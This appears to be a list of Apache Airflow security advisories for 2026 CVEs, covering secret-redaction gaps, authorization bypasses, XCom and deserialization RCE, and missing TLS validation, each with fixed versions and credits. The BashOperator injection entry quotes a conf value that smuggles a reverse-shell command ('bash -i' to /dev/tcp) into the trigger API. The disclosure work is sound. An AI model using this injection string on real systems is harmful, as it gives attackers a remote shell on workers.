A bug in the GET `/api/v2/connections/{connection_id}` REST API endpoint in Apache Airflow allowed an authenticated UI/API user with Connection-read permission to retrieve secrets stored in a Connection&#x27;s `extra` JSON blob under field names not present in the redaction allowlist (`DEFAULT_SENSITIVE_FIELDS`) — for example, official Slack-provider credential field names were returned in plaintext. Affects deployments that store credentials in Connection `extra` blobs and grant Connection-read access to multiple users. Users are advised to upgrade to `apache-airflow` 3.2.2 or later. As a defense-in-depth mitigation, deployment operators can store sensitive credential values in a secret-backend rather than inlined into the Connection&#x27;s `extra` field.

### References
* https://github.com/apache/airflow/pull/66673
* https://lists.apache.org/thread/r2q93dg2wp5h9sd9vh6y4y5ljqd9crdd


### Credits
* Or Sahar, Secure From Scratch (finder)
* Jarek Potiuk (@potiuk) (remediation developer)


## OpenSearch task-log handler leaks credentials embedded in the host URL ## { #CVE-2026-43826 }

CVE-2026-43826 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-43826) [\[CVE json\]](./CVE-2026-43826.cve.json) [\[OSV json\]](./CVE-2026-43826.osv.json)



_Last updated: 2026-05-10T20:27:25.758Z_

### Affected

* Apache Airflow Providers OpenSearch before 1.9.1


### Description

The OpenSearch logging provider, when configured with a `host` URL that embeds credentials (for example `https://user:password@server.example.com:9200`), wrote the full host URL — including the embedded credentials — into task logs. Any user with task-log read permission could harvest the backend credentials. Users are advised to upgrade to `apache-airflow-providers-opensearch` 1.9.1 or later and, as a defense-in-depth measure, configure the backend credentials via a secret backend rather than embedding them in the `[opensearch] host` URL.

### References
* https://github.com/apache/airflow/pull/65509
* https://lists.apache.org/thread/bxsrqx1vwssovnwnrvgh9xcosptmf73y


### Credits
* Aleksandr Sozinov (finder)
* Owen-CH-Leung (finder)
* Jarek Potiuk (remediation developer)


## Prevent unauthorized access to team-scoped secrets in AWS Secrets Manager and SSM Parameter Store backends ## { #CVE-2026-42526 }

CVE-2026-42526 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-42526) [\[CVE json\]](./CVE-2026-42526.cve.json) [\[OSV json\]](./CVE-2026-42526.osv.json)



_Last updated: 2026-05-20T01:48:06.454Z_

### Affected

* Apache Airflow Amazon provider before 9.28.0


### Description

In the AWS Secrets Manager and SSM Parameter Store secrets backends of `apache-airflow-providers-amazon` prior to 9.28.0, the team-scoping logic could resolve a `conn_id` containing a `/` (e.g. `&quot;my_team/conn&quot;`) to the same path as another team&#x27;s team-scoped secret when the caller had no team context. A privileged caller without team context could therefore retrieve another team&#x27;s secret by crafting a colliding `conn_id`. Fixed in 9.28.0 by switching the team-scope separator to `--` and rejecting team-shaped `conn_id`s when team context is absent. Affects the experimental multi-tenant teams feature only. Users are recommended to upgrade to `apache-airflow-providers-amazon` 9.28.0, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/65703
* https://lists.apache.org/thread/0092sz5g520d3qqjb01wd61myqlgjtyn


### Credits
* Justin Pakzad (remediation developer)


## Rendered template truncation bypasses nested sensitive-key masking ## { #CVE-2026-42360 }

CVE-2026-42360 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-42360) [\[CVE json\]](./CVE-2026-42360.cve.json) [\[OSV json\]](./CVE-2026-42360.osv.json)



_Last updated: 2026-11-03T06:20:58.876Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s rendered-template field handling caused nested sensitive-key masking (e.g. nested `password` / `token` / `secret` / `api_key` keys inside a JSON template structure) to be bypassed when the rendered field exceeded `[core] max_templated_field_length`: Airflow stringified the structure before redaction, losing the nested key context, and persisted the plaintext value into `rendered_fields`. An authenticated UI/API user with permission to read rendered template fields could harvest secret values intended to be masked. Affects deployments where Dag authors pass structured JSON to operators with nested sensitive keys. This is a variant of `CWE-200` previously addressed for the user-registered `mask_secret()` patterns in CVE-2025-68438; that fix did not cover the nested sensitive-keyword allowlist. Users who already upgraded for CVE-2025-68438 should additionally upgrade to `apache-airflow` 3.2.2 or later to cover the nested-key path.

### References
* https://github.com/apache/airflow/pull/65906
* https://lists.apache.org/thread/obj79bpxnl7r5olz1gsn0g94y88glnl4


### Credits
* Vincent55 (finder)
* Jarek Potiuk (remediation developer)


## Authenticated RCE via XCom PATCH endpoint — XComUpdateBody missing FORBIDDEN_XCOM_KEYS validator ## { #CVE-2026-42359 }

CVE-2026-42359 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-42359) [\[CVE json\]](./CVE-2026-42359.cve.json) [\[OSV json\]](./CVE-2026-42359.osv.json)



_Last updated: 2026-11-03T06:20:57.712Z_

### Affected

* Apache Airflow from 3.2.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s XCom PATCH endpoint `PATCH /api/v2/xcomEntries/{key}` allowed an authenticated UI/API user with XCom write permission on a Dag to set XCom entries under reserved key names (e.g. `return_value`) that the matching POST endpoint already validated against `FORBIDDEN_XCOM_KEYS`. The endpoint also accepted serialized payload shapes the triggerer&#x27;s deserializer treats as code; combined, this allowed RCE on the triggerer when the affected task next deferred. Affects deployments where untrusted users have XCom write permission on Dags that defer to the triggerer. This is a fix-bypass of CVE-2026-33858: PR #64148 added the `FORBIDDEN_XCOM_KEYS` validator only on the POST/set path; the PATCH path was not covered. Users who already upgraded for CVE-2026-33858 should additionally upgrade to `apache-airflow` 3.2.2 or later to cover the PATCH-path bypass.

### References
* https://github.com/apache/airflow/pull/65915
* https://lists.apache.org/thread/g8dqykpf1p90tysq8tln4qtkqwb1038s
* https://www.cve.org/CVERecord?id=CVE-2026-33858


### Credits
* Jeff Vier (@boinger) (finder)
* Anisto Mejin (Izat) (finder)
* Venkatraman Kumar (r3dw0lfsec), Securin (finder)
* Jarek Potiuk (remediation developer)


## Variable masker depth-limit bypass returns cleartext nested secrets ## { #CVE-2026-42358 }

CVE-2026-42358 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-42358) [\[CVE json\]](./CVE-2026-42358.cve.json) [\[OSV json\]](./CVE-2026-42358.osv.json)



_Last updated: 2026-11-03T06:20:56.563Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s Variable response masker caused nested-key redaction (triggered by secret-suffixed key names like `password`, `token`, `secret`, `api_key`) to be bypassed when the JSON value&#x27;s nesting depth exceeded the shared secrets masker&#x27;s recursion limit: the masker returned the original nested item before checking the sensitive key name. An authenticated UI/API user with Variable read permission could harvest plaintext secret values stored under sensitive keys nested deep enough to exceed the masker&#x27;s depth cap. Affects deployments that store sensitive values inside deeply-nested JSON Variables. This is a residual gap in the fix for CVE-2026-32690 (which covered shallower nesting via `max_depth=1`); the depth-limit boundary itself was not raised, so the same key-name bypass pattern reappears beyond the recursion cap. Users who already upgraded for CVE-2026-32690 should additionally upgrade to `apache-airflow` 3.2.2 or later to cover the deep-nesting path.

### References
* https://github.com/apache/airflow/pull/65912
* https://lists.apache.org/thread/33635mv3zjb75wn5453c5yf9trs8x2om


### Credits
* Vincent55 (confirmed in original report sign-off) (finder)
* Aymane MAZGUITI – unclej4ck (finder)
* Ilyase Dehy – Albert (finder)
* Jarek Potiuk (remediation developer)


## BashOperator Jinja2 injection via dag_run.conf — low-privilege user pattern ## { #CVE-2026-42252 }

CVE-2026-42252 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-42252) [\[CVE json\]](./CVE-2026-42252.cve.json) [\[OSV json\]](./CVE-2026-42252.osv.json)



_Last updated: 2026-11-03T06:20:55.419Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.2


### Description

Apache Airflow&#x27;s official documentation at `core-concepts/dag-run.html` (&quot;Passing Parameters when triggering Dags&quot;) showed a verbatim `BashOperator(bash_command=&quot;echo value: {{ dag_run.conf[&#x27;conf1&#x27;] }}&quot;)` example without any quoting / sanitization warning. Dag authors who copied the pattern verbatim into deployments where users had `Dag.can_trigger` permission on the affected Dag (typical multi-team deployments, hosted offerings exposing a trigger API) could be exposed to shell-metacharacter injection via the `conf` field of the trigger API: an authenticated trigger user could supply `&quot;; bash -i &gt;&amp; /dev/tcp/.../9999 0&gt;&amp;1; #&quot;` as a `conf` value and reach an `os.exec` on the worker. This CVE covers the documentation correction in `apache/airflow` PR 64129 — the pattern in the docs example now includes explicit shell-quoting and a safety caveat. Affects deployments whose Dag code was modeled on the pre-correction docs example. Same class as the prior CVE-2025-50213 and CVE-2025-27018 documentation-pattern fixes. Users are advised to upgrade to `apache-airflow` 3.2.2 or later to pick up the corrected documentation shipped with the release.

### References
* https://github.com/apache/airflow/pull/64129
* https://lists.apache.org/thread/8f4sc0rfn154jprmnwtmlst4p9zfw3w7


### Credits
* anonymous (finder)
* Kevin Yang (sjyangkevin) (remediation developer)


## API authorization bypass: bulk TaskInstances allows cross-DAG mutation ## { #CVE-2026-41084 }

CVE-2026-41084 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-41084) [\[CVE json\]](./CVE-2026-41084.cve.json) [\[OSV json\]](./CVE-2026-41084.osv.json)



_Last updated: 2026-11-03T06:20:54.258Z_

### Affected

* Apache Airflow from 3.2.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s bulk Task Instances API (`PATCH/DELETE /api/v2/dags/{dag_id}/dagRuns/{dag_run_id}/taskInstances`) evaluated authorization against the `dag_id` resolved from the URL path while operating on the `dag_id` / `dag_run_id` extracted from request-body entity fields. An authenticated UI/API user with edit permission on one Dag could mutate Task Instance state in any other Dag by keeping the authorized Dag&#x27;s ID in the URL path and naming the target Dag&#x27;s IDs in the request body entities. Affects deployments that rely on per-Dag edit-scope to keep Task Instance state isolated between teams. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/64288
* https://lists.apache.org/thread/w0hdcqfr71hf9rl1bwvpjs7q9yp1bldk


### Credits
* Pirikara (finder)
* GPK (gopidesupavan) (remediation developer)


## Elasticsearch task-log handler leaks credentials embedded in the host URL ## { #CVE-2026-41018 }

CVE-2026-41018 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-41018) [\[CVE json\]](./CVE-2026-41018.cve.json) [\[OSV json\]](./CVE-2026-41018.osv.json)



_Last updated: 2026-05-10T20:38:57.776Z_

### Affected

* Apache Airflow Providers Elasticsearch before 6.5.3


### Description

The Elasticsearch logging provider, when configured with a `host` URL that embeds credentials (for example `https://user:password@server.example.com:9200`), wrote the full host URL — including the embedded credentials — into task logs. Any user with task-log read permission could harvest the backend credentials. Users are advised to upgrade to `apache-airflow-providers-elasticsearch` 6.5.3 or later and, as a defense-in-depth measure, configure the backend credentials via a secret backend rather than embedding them in the `[elasticsearch] host` URL.

### References
* https://github.com/apache/airflow/pull/65349
* https://lists.apache.org/thread/wz5l58drprmwlv6jxnq466x24jqbbhp7


### Credits
* Aleksandr Sozinov (finder)
* Jarek Potiuk (remediation developer)


## JWT cookie missing Secure flag in JWTRefreshMiddleware behind HTTPS-terminating proxy ## { #CVE-2026-41017 }

CVE-2026-41017 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-41017) [\[CVE json\]](./CVE-2026-41017.cve.json) [\[OSV json\]](./CVE-2026-41017.osv.json)



_Last updated: 2026-11-03T06:20:53.107Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.2


### Description

Apache Airflow&#x27;s `JWTRefreshMiddleware` set the JWT auth cookie without the `Secure` flag, so deployments running the Airflow API server behind an HTTPS-terminating reverse proxy (e.g. nginx / Envoy / a managed load balancer that terminates TLS and forwards plaintext to the API server, the default cloud-native topology) would have the user&#x27;s session JWT replayed over any cleartext HTTP request to the same host. A network-positioned attacker (Wi-Fi MITM, hostile LAN, captive-portal proxy) could induce a logged-in user&#x27;s browser to issue an HTTP request to the deployment&#x27;s hostname and capture the JWT cookie out of that request, then replay it against the authenticated API. Affects deployments where the Airflow API server is reached through a TLS-terminating proxy and the cookie&#x27;s secure-by-default protection is load-bearing for session integrity. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/65348
* https://lists.apache.org/thread/9jx0sk49c1250zflx0q3clc717qgjdch


### Credits
* Ran (@eddieran) (finder)
* Jarek Potiuk (remediation developer)


## No certificate validation on SMTP STARTTLS connections in SMTP provider ## { #CVE-2026-41016 }

CVE-2026-41016 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-41016) [\[CVE json\]](./CVE-2026-41016.cve.json) [\[OSV json\]](./CVE-2026-41016.osv.json)



_Last updated: 2026-11-03T08:34:26.197Z_

### Affected

* Apache Airflow Providers SMTP from 2.0.0 before 3.0.0


### Description

Apache Airflow's SMTP provider `SmtpHook` called Python's `smtplib.SMTP.starttls()` without an SSL context, so no certificate validation was performed on the TLS upgrade. A man-in-the-middle between the Airflow worker and the SMTP server could present a self-signed certificate, complete the STARTTLS upgrade, and capture the SMTP credentials sent during the subsequent `login()` call. Users are advised to upgrade to the `apache-airflow-providers-smtp` version that contains the fix.

### References
* https://github.com/apache/airflow/pull/65346
* https://lists.apache.org/thread/gb202qy5r31bgdd3d51d7s5o1jh40kc4


### Credits
* Francis Bergin (@francisbergin) (finder)
* Jarek Potiuk (remediation developer)


## per-DAG RBAC bypass on /ui/partitioned_dag_runs endpoints ## { #CVE-2026-41014 }

CVE-2026-41014 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-41014) [\[CVE json\]](./CVE-2026-41014.cve.json) [\[OSV json\]](./CVE-2026-41014.osv.json)



_Last updated: 2026-11-03T06:20:51.911Z_

### Affected

* Apache Airflow from 3.2.0 before 3.2.2


### Description

The partitioned_dag_runs endpoints in the Airflow UI enforced only asset-level access control, not per-Dag authorization. An authenticated UI/API user with global Asset:read permission could enumerate partition run state, schedule configuration, and asset wiring for Dags they were not authorized to read. Affects deployments that rely on per-Dag read scoping while granting users broader Asset access. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/65344
* https://lists.apache.org/thread/12nbzwwby7g883w2j13gn7ny1545xob9


### Credits
* Yalguun Tumenkhuu (fg0x0) (finder)
* Jarek Potiuk (remediation developer)


## DAG authorization bypass on /ui/structure/structure_data ## { #CVE-2026-40963 }

CVE-2026-40963 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40963) [\[CVE json\]](./CVE-2026-40963.cve.json) [\[OSV json\]](./CVE-2026-40963.osv.json)



_Last updated: 2026-11-03T06:20:50.781Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.2


### Description

The structure_data endpoint in the Airflow UI returned external dependency graph nodes for linked Dags without checking whether the caller had read permission on those linked Dags. An authenticated UI/API user authorized for one Dag could enumerate linked Dag IDs and dependency metadata for other Dags they were not authorized to read. Affects deployments that rely on per-Dag read scoping to keep Dag dependency topology private across teams. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/65342
* https://lists.apache.org/thread/s907bhsksc37m59f0loqjcp1ryobrr60


### Credits
* Masamune - Unit515 OPSWAT (finder)
* Jarek Potiuk (remediation developer)


## Open Redirect Bypass Vulnerability ## { #CVE-2026-40961 }

CVE-2026-40961 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40961) [\[CVE json\]](./CVE-2026-40961.cve.json) [\[OSV json\]](./CVE-2026-40961.osv.json)



_Last updated: 2026-11-03T06:20:49.648Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.2


### Description

A bug in the login redirect route in Apache Airflow allowed authenticated users to craft URLs that bypassed the `is_safe_url` check, enabling redirection from a trusted Airflow domain to an attacker-controlled origin. Users are advised to upgrade to `apache-airflow` 3.2.2 or later. As a defense-in-depth mitigation, deployment operators can place Airflow behind a reverse proxy that strips off-domain `next=` query parameters before they reach the login endpoint.

### References
* https://github.com/apache/airflow/pull/65557
* https://lists.apache.org/thread/qmt8ksh7gty6b8hr9w294t94j36jdv1q


### Credits
* Fushuling@secsys (finder)
* RacerZ@secsys (finder)
* Aritra Basu (remediation developer)


## OAuth Login CSRF — Missing State Parameter in Keycloak Auth Manager ## { #CVE-2026-40948 }

CVE-2026-40948 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40948) [\[CVE json\]](./CVE-2026-40948.cve.json) [\[OSV json\]](./CVE-2026-40948.osv.json)



_Last updated: 2026-04-19T23:44:07.936Z_

### Affected

* Apache Airflow Providers Keycloak from 0.0.1 before 0.7.0


### Description

The Keycloak authentication manager in `apache-airflow-providers-keycloak` did not generate or validate the OAuth 2.0 `state` parameter on the login / login-callback flow, and did not use PKCE. An attacker with a Keycloak account in the same realm could deliver a crafted callback URL to a victim's browser and cause the victim to be logged into the attacker's Airflow session (login-CSRF / session fixation), where any credentials the victim subsequently stored in Airflow Connections would be harvestable by the attacker. Users are advised to upgrade `apache-airflow-providers-keycloak` to 0.7.0 or later.

### References
* https://github.com/apache/airflow/pull/64114
* https://lists.apache.org/thread/kc0odpr70hbqhdb9ksnz42fkqz2xld9q


### Credits
* Haruki Oyama (Waseda University) (finder)


## Import Errors API Leaks Unauthorized DAG Stack Traces via Incomplete Per-File RBAC Enforcement ## { #CVE-2026-40913 }

CVE-2026-40913 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40913) [\[CVE json\]](./CVE-2026-40913.cve.json) [\[OSV json\]](./CVE-2026-40913.osv.json)



_Last updated: 2026-11-09T09:59:57.622Z_

### Affected

* Apache Airflow before 3.4.0


### Description

Apache Airflow's public Import Errors API returns the raw parse-failure stack trace to any user with the `ImportError.can_read` permission when the failing file has no registered DAG. This happens when a file fails to parse before any DAG is defined, or when all of its previously registered DAGs are removed but the parse error remains. Users who should not see that file's details can read stack traces that may expose file paths and code.<br><br>Users are advised to upgrade to Apache Airflow 3.4.0 or later, which restricts these stack traces to users with the new `IMPORT_ERRORS_ALL` permission.

### References
* https://github.com/apache/airflow/pull/69790
* https://lists.apache.org/thread.html/t04l76dtx12m5cw8zfsnzo9r5rqnw0qv


### Credits
* se1en (finder)
* Jarek Potiuk (remediation developer)


## Arbitrary File Read via Log Symlink following in FileTaskHandler ## { #CVE-2026-40861 }

CVE-2026-40861 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40861) [\[CVE json\]](./CVE-2026-40861.cve.json) [\[OSV json\]](./CVE-2026-40861.osv.json)



_Last updated: 2026-11-03T06:20:48.514Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

A Dag author could either (a) create a symlink under their task&#x27;s log directory pointing to an arbitrary file readable by the API server process (read-path attack — e.g. `/etc/passwd` or `airflow.cfg`) or (b) supply a `task_id` containing `..` sequences accepted by the Task SDK&#x27;s `KEY_REGEX` (write-path attack), and in both cases the FileTaskHandler resolves the log path outside the configured `base_log_folder`, leaking or overwriting arbitrary files. Only affects deployments where the worker log folder is shared with the API server. Users are advised to upgrade to `apache-airflow` 3.2.2 or later. As a defense-in-depth mitigation, deploy the worker and API server with separate log volumes so that worker-controlled paths cannot reach the API server&#x27;s filesystem.

### References
* https://github.com/apache/airflow/pull/65325
* https://lists.apache.org/thread/823334db2559xjlwt59gpzjz47thnscl


### Credits
* Silas Boch (finder)
* Lakshmikanthan K (letchupkt) (finder)
* Jarek Potiuk (remediation developer)


## Assets graph view bypasses DAG level access control displaying unrelated topologies and all DAGs names to unauthorized users ## { #CVE-2026-40690 }

CVE-2026-40690 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-40690) [\[CVE json\]](./CVE-2026-40690.cve.json) [\[OSV json\]](./CVE-2026-40690.osv.json)



_Last updated: 2026-11-03T06:20:47.344Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.1


### Description

The asset dependency graph did not restrict nodes by the viewer's DAG read permissions: a user with read access to at least one DAG could browse the asset graph for any other asset in the deployment and learn the existence and names of DAGs and assets outside their authorized scope.<br><br>Users are recommended to upgrade to version 3.2.1, which fixes this issue.<br>

### References
* https://github.com/apache/airflow/pull/65273
* https://lists.apache.org/thread/bqt7y4g2cpj396b0sd20lv510ff19ndl


### Credits
* Saurabh (finder)
* Jarek Potiuk (remediation developer)


## Dags endpoint might provide access to otherwise inaccessible entities ## { #CVE-2026-38743 }

CVE-2026-38743 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-38743) [\[CVE json\]](./CVE-2026-38743.cve.json) [\[OSV json\]](./CVE-2026-38743.osv.json)



_Last updated: 2026-11-03T06:20:46.173Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.1


### Description

<p></p><span style="background-color: rgb(255, 255, 255);">The authenticated </span><code>/ui/dags</code><span style="background-color: rgb(255, 255, 255);">&nbsp;endpoint did not enforce per-DAG access control on embedded Human-in-the-Loop (HITL) and TaskInstance records: a logged-in Airflow user with read access to at least one DAG could retrieve HITL prompts (including their request parameters) and full TaskInstance details for DAGs outside their authorized scope. Because HITL prompts and TaskInstance fields routinely carry operator parameters and free-form context attached to a task, the leak widens visibility of DAG-run data beyond the intended per-DAG RBAC boundary for every authenticated user.<br></span><br>Users are recommended to upgrade to version 3.2.1 , which fixes this issue.

### References
* https://github.com/apache/airflow/pull/64822
* https://lists.apache.org/thread/sk2wj0x48o8qb4p7c47gvnhjbm0mg396


### Credits
* Jed Cunningham (finder)
* Kevin Yang (remediation developer)


## Authorization bypass in DagRun wait endpoint (XCom exposure) ## { #CVE-2026-34538 }

CVE-2026-34538 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-34538) [\[CVE json\]](./CVE-2026-34538.cve.json) [\[OSV json\]](./CVE-2026-34538.osv.json)



_Last updated: 2026-11-03T06:20:45.029Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

Apache Airflow versions 3.0.0 through 3.1.8 <span style="background-color: rgb(255, 255, 255);">DagRun wait endpoint returns XCom result values even to users who only have DAG Run read permissions, such as the Viewer role.<span style="background-color: rgb(255, 255, 255);">This behavior conflicts with the FAB RBAC model, which treats XCom as a separate protected resource, and with the security model documentation that defines the Viewer role as read-only.</span><br></span><br><span style="background-color: rgb(255, 255, 255);">Airflow uses the FAB Auth Manager to manage access control on a per-resource basis. The Viewer role is intended to be read-only by default, and the security model documentation defines Viewer users as those who can inspect DAGs without accessing sensitive execution results.</span><br><br>Users are recommended to upgrade to Apache Airflow 3.2.0 which resolves this issue.<br><br><br>

### References
* https://github.com/apache/airflow/pull/64415
* https://lists.apache.org/thread/9mq3msqhmgjwdzbr6bgthj4brb3oz9fl


### Credits
* selen (finder)
* Kevin Yang (remediation developer)


## Unsafe Deserialization via Legacy Serialization Keys (__type/__var) Bypass in XCom API ## { #CVE-2026-33858 }

CVE-2026-33858 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-33858) [\[CVE json\]](./CVE-2026-33858.cve.json) [\[OSV json\]](./CVE-2026-33858.osv.json)



_Last updated: 2026-11-03T06:20:43.856Z_

### Affected

* Apache Airflow from 3.1.8 before 3.2.0


### Description

<p>Dag Authors, who normally should not be able to execute code in the webserver context could craft XCom payload causing the webserver to execute arbitrary code. Since Dag Authors are already highly trusted, severity of this issue is Low.</p><br>Users are recommended to upgrade to Apache Airflow 3.2.0, which resolves this issue.<br><br><br><br>

### References
* https://github.com/apache/airflow/pull/64148
* https://lists.apache.org/thread/1npt3o2x81s0gw9tmfcv4n7p1z9hdmy0


### Credits
* wooseokdotkim (finder)
* Amogh Desai (remediation developer)


## DAG author RCE on webserver via unrestricted import_string() in BaseSerialization.deserialize() ## { #CVE-2026-33264 }

CVE-2026-33264 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-33264) [\[CVE json\]](./CVE-2026-33264.cve.json) [\[OSV json\]](./CVE-2026-33264.osv.json)



_Last updated: 2026-11-03T06:20:42.721Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.0


### Description

A bug in `BaseSerialization.deserialize()` allowed unrestricted `import_string()` of attacker-controlled class paths when the Scheduler / API Server loaded a serialized DAG: a DAG author could embed a malicious trigger into a DAG to gain remote code execution on the API Server / Scheduler process, crossing the Airflow security boundary that DAG-author code must never execute in those processes. Users are advised to upgrade to `apache-airflow` 3.3.0 or later. As a defense-in-depth mitigation, deployments where DAG-author trust is limited can restrict the `[core] allowed_deserialization_classes` config to a narrow allowlist.

### References
* https://github.com/apache/airflow/pull/66002
* https://github.com/apache/airflow/pull/68528
* https://lists.apache.org/thread/otvdw8qt2y7xy2n5nq9xby9ky4rf5ltj


### Credits
* Ziyu Lin (finder)
* bugbunny.ai (tool)
* intadd (GitHub handle: @intadd) (finder)
* K (finder)
* Amogh Desai (@amoghrajesh) (remediation developer)
* Jarek Potiuk (remediation developer)


## TLS Certificate Verification Disabled in Databricks Provider K8s Token Exchange ## { #CVE-2026-32794 }

CVE-2026-32794 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-32794) [\[CVE json\]](./CVE-2026-32794.cve.json) [\[OSV json\]](./CVE-2026-32794.osv.json)



_Last updated: 2026-03-30T21:43:36.022Z_

### Affected

* Apache Airflow Provider for Databricks from 1.10.0 before 1.12.0


### Description

<p>Improper Certificate Validation vulnerability in Apache Airflow Provider for Databricks. Provider code did not validate certificates for connections to Databricks back-end which could result in a man-of-a-middle attack that traffic is intercepted and manipulated or credentials exfiltrated w/o notice.</p><p>This issue affects Apache Airflow Provider for Databricks: from 1.10.0 before 1.12.0.</p><p>Users are recommended to upgrade to version 1.12.0, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/63704
* https://lists.apache.org/thread/hn17yqsgsdtl81llvhf80rkp53hnz5nb


### Credits
* Kai Aizen (reporter)
* Marcin Wojtyczka (remediation developer)


## 3.x - Nested Variable Secret Values Bypass Redaction via max_depth=1 ## { #CVE-2026-32690 }

CVE-2026-32690 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-32690) [\[CVE json\]](./CVE-2026-32690.cve.json) [\[OSV json\]](./CVE-2026-32690.osv.json)



_Last updated: 2026-11-03T06:20:41.553Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

Secrets in Variables saved as JSON dictionaries were not properly redacted - in case thee variables were retrieved by the user the secrets stored as nested fields were not masked.<br><br>If you do not store variables with sensitive values in JSON form, you are not affected. Otherwise please upgrade to Apache Airflow 3.2.0 that has the fix implemented<br><br>

### References
* https://github.com/apache/airflow/pull/63480
* https://lists.apache.org/thread/7rnzxofntcznqxnhsmjvvlvygwph7rn5


### Credits
* Nguyen Anh Binh [IA Lab – FPT University] (finder)
* Kevin Yang (remediation developer)


## Users with asset materialization permisssions could trigger Dags they had no access to ## { #CVE-2026-32228 }

CVE-2026-32228 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-32228) [\[CVE json\]](./CVE-2026-32228.cve.json) [\[OSV json\]](./CVE-2026-32228.osv.json)



_Last updated: 2026-11-03T06:20:40.403Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

UI / API User with asset materialize permission could trigger dags they had no access to.<br>Users are advised to migrate to Airflow version 3.2.0 that fixes the issue.

### References
* https://github.com/apache/airflow/pull/63338
* https://lists.apache.org/thread/s7c75txgt4qf2rofcn43szfwgcrzy0nj


### Credits
* Masamune - Unit515 OPSWAT (finder)
* Ahmad Abuzaid (finder)
* Pierre Jeambrun (remediation developer)


## JWT token appearing in logs ## { #CVE-2026-31987 }

CVE-2026-31987 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-31987) [\[CVE json\]](./CVE-2026-31987.cve.json) [\[OSV json\]](./CVE-2026-31987.osv.json)



_Last updated: 2026-11-03T06:20:39.274Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

JWT Tokens used by tasks were exposed in logs. This could allow UI users to act as Dag Authors. <br>Users are advised to upgrade to Airflow version that contains fix.<br><br>Users are recommended to upgrade to version 3.2.0, which fixes this issue. <br><br>

### References
* https://github.com/apache/airflow/pull/62964
* https://github.com/apache/airflow/issues/62428
* https://github.com/apache/airflow/issues/62773
* https://lists.apache.org/thread/pvsrtxzwo9xy6xgknmwslv4zrw70kt6g


### Credits
* unixengineer (finder)
* Jason Imison (finder)
* Pineapple (remediation developer)


## Exposing stack trace in case of constraint error ## { #CVE-2026-30912 }

CVE-2026-30912 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-30912) [\[CVE json\]](./CVE-2026-30912.cve.json) [\[OSV json\]](./CVE-2026-30912.osv.json)



_Last updated: 2026-11-03T06:20:38.131Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.0


### Description

In case of SQL errors, exception/stack trace of errors was exposed in API even if "api/expose_stack_traces" was set to false. That could lead to exposing additional information to potential attacker. Users are recommended to upgrade to Apache Airflow 3.2.0, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/63028
* https://lists.apache.org/thread/tp6kz1hnfb3zsrrtg19myo8x5x80w8r9


### Credits
* Masamune - Unit515 OPSWAT (finder)
* Jason(Zhe-You) Liu (remediation developer)


## Execution API HITL Endpoints Missing Per-Task Authorization ## { #CVE-2026-30911 }

CVE-2026-30911 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-30911) [\[CVE json\]](./CVE-2026-30911.cve.json) [\[OSV json\]](./CVE-2026-30911.osv.json)



_Last updated: 2026-11-03T06:20:36.992Z_

### Affected

* Apache Airflow from 3.1.0 before 3.1.8


### Description

Apache Airflow versions 3.1.0 through 3.1.7 missing authorization vulnerability in the Execution API's Human-in-the-Loop (HITL) endpoints that allows any authenticated task instance to read, approve, or reject HITL workflows belonging to any other task instance.<br><br><br>Users are recommended to upgrade to Apache Airflow 3.1.8 or later, which resolves this issue.<br><br>

### References
* https://github.com/apache/airflow/pull/62886
